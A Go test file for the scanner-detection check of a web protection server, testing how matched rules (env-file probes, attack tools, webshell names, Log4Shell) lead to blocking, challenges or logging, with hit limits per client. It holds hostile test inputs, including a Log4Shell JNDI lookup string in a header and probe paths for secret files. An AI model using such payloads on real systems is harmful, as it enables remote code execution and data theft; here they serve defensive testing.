package check

import (
	"bytes"
	"net/http"
	"server_torii/internal/action"
	"server_torii/internal/config"
	"server_torii/internal/logx"
	"server_torii/internal/ratelimit"
	"server_torii/internal/request"
	"server_torii/internal/scanner"
	"server_torii/internal/state"
	"strings"
	"testing"
	"time"
)

func scannerRuleSet(actions map[string]action.Action) *config.RuleSet {
	return &config.RuleSet{
		Scanner:   &config.ScannerRule{Enabled: true, Actions: actions},
		Challenge: &config.ChallengeRule{},
	}
}

func TestScanner(t *testing.T) {
	const (
		block     = action.ActionBlock
		challenge = action.ActionChallenge
		observe   = action.ActionObserve
	)
	type actions = map[string]action.Action
	// The request matches secrets.env, tools.attack and stack.php, in the order of the library.
	const uri, ua = "/.env/a.php", "sqlmap/1.7"
	for _, tt := range []struct {
		name    string
		uri     string
		actions actions
		want    string // the action applied
		rule    string
	}{
		{"block", uri, actions{"secrets.env": block}, "block", "secrets.env"},
		{"challenge", uri, actions{"tools.attack": challenge}, "challenge", "tools.attack"},
		{"observe", uri, actions{"stack.php": observe}, "observe", "stack.php"},
		{"nothing matched", "/", actions{"secrets.env": block, "stack.php": challenge}, "", ""},
		{"matched rule without an action", uri, actions{"secrets.vcs": block}, "", ""},
		{"no actions", uri, actions{}, "", ""},
		{"block after challenge", uri, actions{"secrets.env": challenge, "tools.attack": challenge, "stack.php": block}, "block", "stack.php"},
		{"block after observe", uri, actions{"secrets.env": observe, "stack.php": block}, "block", "stack.php"},
		{"challenge after observe", uri, actions{"secrets.env": observe, "stack.php": challenge}, "challenge", "stack.php"},
		{"observe after challenge", uri, actions{"secrets.env": challenge, "stack.php": observe}, "challenge", "secrets.env"},
		{"first of several blocks", uri, actions{"secrets.env": block, "stack.php": block}, "block", "secrets.env"},
		{"first of several challenges", uri, actions{"tools.attack": challenge, "stack.php": challenge}, "challenge", "tools.attack"},
		{"first of several observations", uri, actions{"tools.attack": observe, "stack.php": observe}, "observe", "tools.attack"},
	} {
		t.Run(tt.name, func(t *testing.T) {
			var out bytes.Buffer
			rt := &state.Runtime{Logs: logx.To(&out)}
			decision := action.NewDecision()
			Scanner(request.UserRequest{RemoteIP: "203.0.113.5", Uri: tt.uri, UserAgent: ua}, scannerRuleSet(tt.actions), decision, rt)

			want := *action.NewDecision()
			switch tt.want {
			case "block":
				want.State, want.Verdict, want.Detail = action.Done, action.VerdictBlock, tt.rule
			case "challenge":
				// The pipeline goes on: the Challenge check passes a client with a clearance.
				want.RequireChallenge, want.Detail = true, tt.rule
			}
			if *decision != want {
				t.Errorf("decision = %+v, want %+v", *decision, want)
			}
			if tt.want != "observe" {
				if out.Len() != 0 {
					t.Errorf("events = %s, want none", out.String())
				}
			} else if got := out.String(); strings.Count(got, "\n") != 1 || !strings.Contains(got, "[info] scanner ") || !strings.Contains(got, " rule="+tt.rule+" ") {
				t.Errorf("events = %q, want one line for %s", got, tt.rule)
			}
		})
	}

	// A rule set without the section does nothing.
	decision := action.NewDecision()
	Scanner(request.UserRequest{Uri: "/.env"}, &config.RuleSet{}, decision, &state.Runtime{})
	if *decision != *action.NewDecision() {
		t.Errorf("without a section: decision = %+v", decision)
	}
}

func TestScannerLooksAtHeaders(t *testing.T) {
	h := http.Header{}
	h.Set("X-Api-Version", "${jndi:ldap://203.0.113.9/a}")
	decision := action.NewDecision()
	Scanner(request.UserRequest{Uri: "/", Headers: h}, scannerRuleSet(map[string]action.Action{"exploits.log4shell": action.ActionBlock}), decision, &state.Runtime{})
	if decision.Verdict != action.VerdictBlock || decision.Detail != "exploits.log4shell" {
		t.Fatalf("decision = %+v", decision)
	}
}

// limitedScanner is a site that blocks for secrets.env, challenges for tools.attack and
// observes webshells.names, once a client has matched more than twice in a minute.
func limitedScanner(t *testing.T, blockDuration time.Duration) (*config.RuleSet, *state.Runtime, *bytes.Buffer) {
	t.Helper()
	engine := action.NewActionRuleEngine(time.Minute)
	t.Cleanup(engine.Stop)
	var out bytes.Buffer
	rt := &state.Runtime{ActionRuleEngine: engine, Logs: logx.To(&out)}
	rt.ScannerHitLimitCounter.Store(ratelimit.NewCounter(16, 60))
	rs := scannerRuleSet(map[string]action.Action{
		"secrets.env": action.ActionBlock, "tools.attack": action.ActionChallenge, "webshells.names": action.ActionObserve,
	})
	rs.Scanner.HitLimit = ratelimit.Rates{{Limit: 2, Window: 60}}
	rs.Scanner.BlockDuration = blockDuration
	return rs, rt, &out
}

// scan sends a request through the Scanner check.
func scan(rs *config.RuleSet, rt *state.Runtime, ip, uri, ua string) action.Decision {
	decision := action.NewDecision()
	Scanner(request.UserRequest{RemoteIP: ip, Uri: uri, UserAgent: ua}, rs, decision, rt)
	return *decision
}

// ruleAction is what the ActionRule check decides about an ordinary request of the client.
func ruleAction(rs *config.RuleSet, rt *state.Runtime, ip string) action.Verdict {
	decision := action.NewDecision()
	ActionRule(request.UserRequest{RemoteIP: ip, Uri: "/"}, rs, decision, rt)
	return decision.Verdict
}

func TestScannerHitLimit(t *testing.T) {
	const ip, other = "203.0.113.5", "203.0.113.6"
	pass := *action.NewDecision()

	t.Run("block", func(t *testing.T) {
		rs, rt, out := limitedScanner(t, 10*time.Minute)
		for i := range 2 {
			if got := scan(rs, rt, ip, "/.env", ""); got != pass {
				t.Fatalf("match %d: decision = %+v, want it only counted", i+1, got)
			}
		}
		if got := out.String(); strings.Count(got, "\n") != 2 || strings.Count(got, " rule=secrets.env action=counted ") != 2 {
			t.Fatalf("events = %s, want two counted matches", got)
		}
		// Ordinary requests are not counted, and another client has a count of its own.
		if got := scan(rs, rt, ip, "/", ""); got != pass {
			t.Fatalf("ordinary request: decision = %+v", got)
		}
		if got := scan(rs, rt, other, "/.env", ""); got != pass {
			t.Fatalf("another client: decision = %+v", got)
		}
		if got := ruleAction(rs, rt, ip); got != action.VerdictAllow {
			t.Fatalf("blocked below the limit: %s", got)
		}

		out.Reset()
		got := scan(rs, rt, ip, "/.env", "")
		if got.State != action.Done || got.Verdict != action.VerdictBlock || got.Detail != "secrets.env" || got.Note != "hit_limit 2/60s" {
			t.Fatalf("above the limit: decision = %+v", got)
		}
		if got := out.String(); strings.Count(got, "\n") != 1 || !strings.Contains(got, `[info] client blocked site=unknown_site ip=203.0.113.5 client=203.0.113.5 cause="Scanner secrets.env" limit=2/60s duration=10m0s `) {
			t.Fatalf("events = %s", got)
		}
		// From now on every request of this client is blocked, and none of the other.
		if got := ruleAction(rs, rt, ip); got != action.VerdictBlock {
			t.Fatalf("ordinary request of the blocked client: %s", got)
		}
		if got := ruleAction(rs, rt, other); got != action.VerdictAllow {
			t.Fatalf("ordinary request of another client: %s", got)
		}
		// The count started anew.
		if got := scan(rs, rt, ip, "/.env", ""); got != pass {
			t.Fatalf("first match after the block: decision = %+v", got)
		}
	})

	t.Run("block only the requests that match", func(t *testing.T) {
		rs, rt, _ := limitedScanner(t, 0)
		scan(rs, rt, ip, "/.env", "")
		scan(rs, rt, ip, "/.env", "")
		for range 2 { // the client stays above the limit
			if got := scan(rs, rt, ip, "/.env", ""); got.Verdict != action.VerdictBlock || got.Note != "hit_limit 2/60s" {
				t.Fatalf("decision = %+v, want a block", got)
			}
		}
		if got := scan(rs, rt, ip, "/", ""); got != pass || ruleAction(rs, rt, ip) != action.VerdictAllow {
			t.Fatalf("an ordinary request is blocked: %+v", got)
		}
	})

	t.Run("challenge", func(t *testing.T) {
		rs, rt, _ := limitedScanner(t, 10*time.Minute)
		// Matches of any rule add up, whether it blocks or challenges.
		if got := scan(rs, rt, ip, "/.env", ""); got != pass {
			t.Fatalf("decision = %+v", got)
		}
		if got := scan(rs, rt, ip, "/", "sqlmap/1.7"); got != pass {
			t.Fatalf("decision = %+v", got)
		}
		got := scan(rs, rt, ip, "/", "sqlmap/1.7")
		if !got.RequireChallenge || got.State != action.Continue || got.Detail != "tools.attack" || got.Note != "hit_limit 2/60s" {
			t.Fatalf("above the limit: decision = %+v", got)
		}
		if got := ruleAction(rs, rt, ip); got != action.VerdictAllow {
			t.Fatalf("a challenge blocked the client: %s", got)
		}
	})

	t.Run("observe is not counted", func(t *testing.T) {
		rs, rt, out := limitedScanner(t, 10*time.Minute)
		for range 5 {
			if got := scan(rs, rt, ip, "/alfa.php", ""); got != pass {
				t.Fatalf("decision = %+v", got)
			}
		}
		if got := out.String(); strings.Count(got, " rule=webshells.names ") != 5 || strings.Contains(got, "action=counted") {
			t.Fatalf("events = %s", got)
		}
		if got := rt.ScannerHitLimitCounter.Load().Query(ip, 60); got != 0 {
			t.Fatalf("%d observations were counted", got)
		}
	})

	t.Run("several limits", func(t *testing.T) {
		rs, rt, _ := limitedScanner(t, 0)
		rs.Scanner.HitLimit = ratelimit.Rates{{Limit: 10, Window: 10}, {Limit: 1, Window: 60}}
		scan(rs, rt, ip, "/.env", "")
		if got := scan(rs, rt, ip, "/.env", ""); got.Verdict != action.VerdictBlock || got.Note != "hit_limit 1/60s" {
			t.Fatalf("decision = %+v, want the second limit exceeded", got)
		}
	})

	t.Run("clients are counted by network", func(t *testing.T) {
		rs, rt, _ := limitedScanner(t, 10*time.Minute)
		scan(rs, rt, "2001:db8::1", "/.env", "")
		scan(rs, rt, "2001:db8::2", "/.env", "")
		if got := scan(rs, rt, "2001:db8::3", "/.env", ""); got.Verdict != action.VerdictBlock || ruleAction(rs, rt, "2001:db8::4") != action.VerdictBlock {
			t.Fatalf("one /64 is not one client: %+v", got)
		}
	})
}

// Without a limit the first match is acted on.
func TestScannerBlocksTheClientAtOnce(t *testing.T) {
	const ip = "203.0.113.5"
	rs, rt, out := limitedScanner(t, time.Minute)
	rs.Scanner.HitLimit = nil
	if got := scan(rs, rt, ip, "/.env", ""); got.Verdict != action.VerdictBlock || got.Detail != "secrets.env" || got.Note != "" {
		t.Fatalf("decision = %+v", got)
	}
	if got := ruleAction(rs, rt, ip); got != action.VerdictBlock {
		t.Fatalf("ordinary request of the blocked client: %s", got)
	}
	// There is no limit to name.
	if got := out.String(); !strings.Contains(got, `client blocked site=unknown_site ip=203.0.113.5 client=203.0.113.5 cause="Scanner secrets.env" duration=1m0s `) {
		t.Fatalf("events = %s", got)
	}
}

// A limit that cannot be counted against is an error, and the rule applies without it.
func TestScannerNilCounter(t *testing.T) {
	rs, rt, out := limitedScanner(t, 0)
	rt.ScannerHitLimitCounter.Store(nil)
	if got := scan(rs, rt, "203.0.113.5", "/.env", ""); got.Verdict != action.VerdictBlock || got.Note != "" {
		t.Fatalf("decision = %+v", got)
	}
	if !strings.Contains(out.String(), "[error] Scanner hit counter is not initialized") {
		t.Fatalf("events = %s", out.String())
	}
}

func BenchmarkScanner(b *testing.B) {
	actions := make(map[string]action.Action)
	for _, rule := range scanner.Rules {
		actions[rule.ID] = action.ActionBlock
	}
	req := chromeWithoutClientHints()
	req.Uri = "/threads/how-to-use-curl.123/page-2?order=date"
	rs, rt := scannerRuleSet(actions), &state.Runtime{}
	b.ReportAllocs()
	for b.Loop() {
		decision := action.Decision{}
		Scanner(req, rs, &decision, rt)
		if decision.State == action.Done {
			b.Fatal("blocked")
		}
	}
}
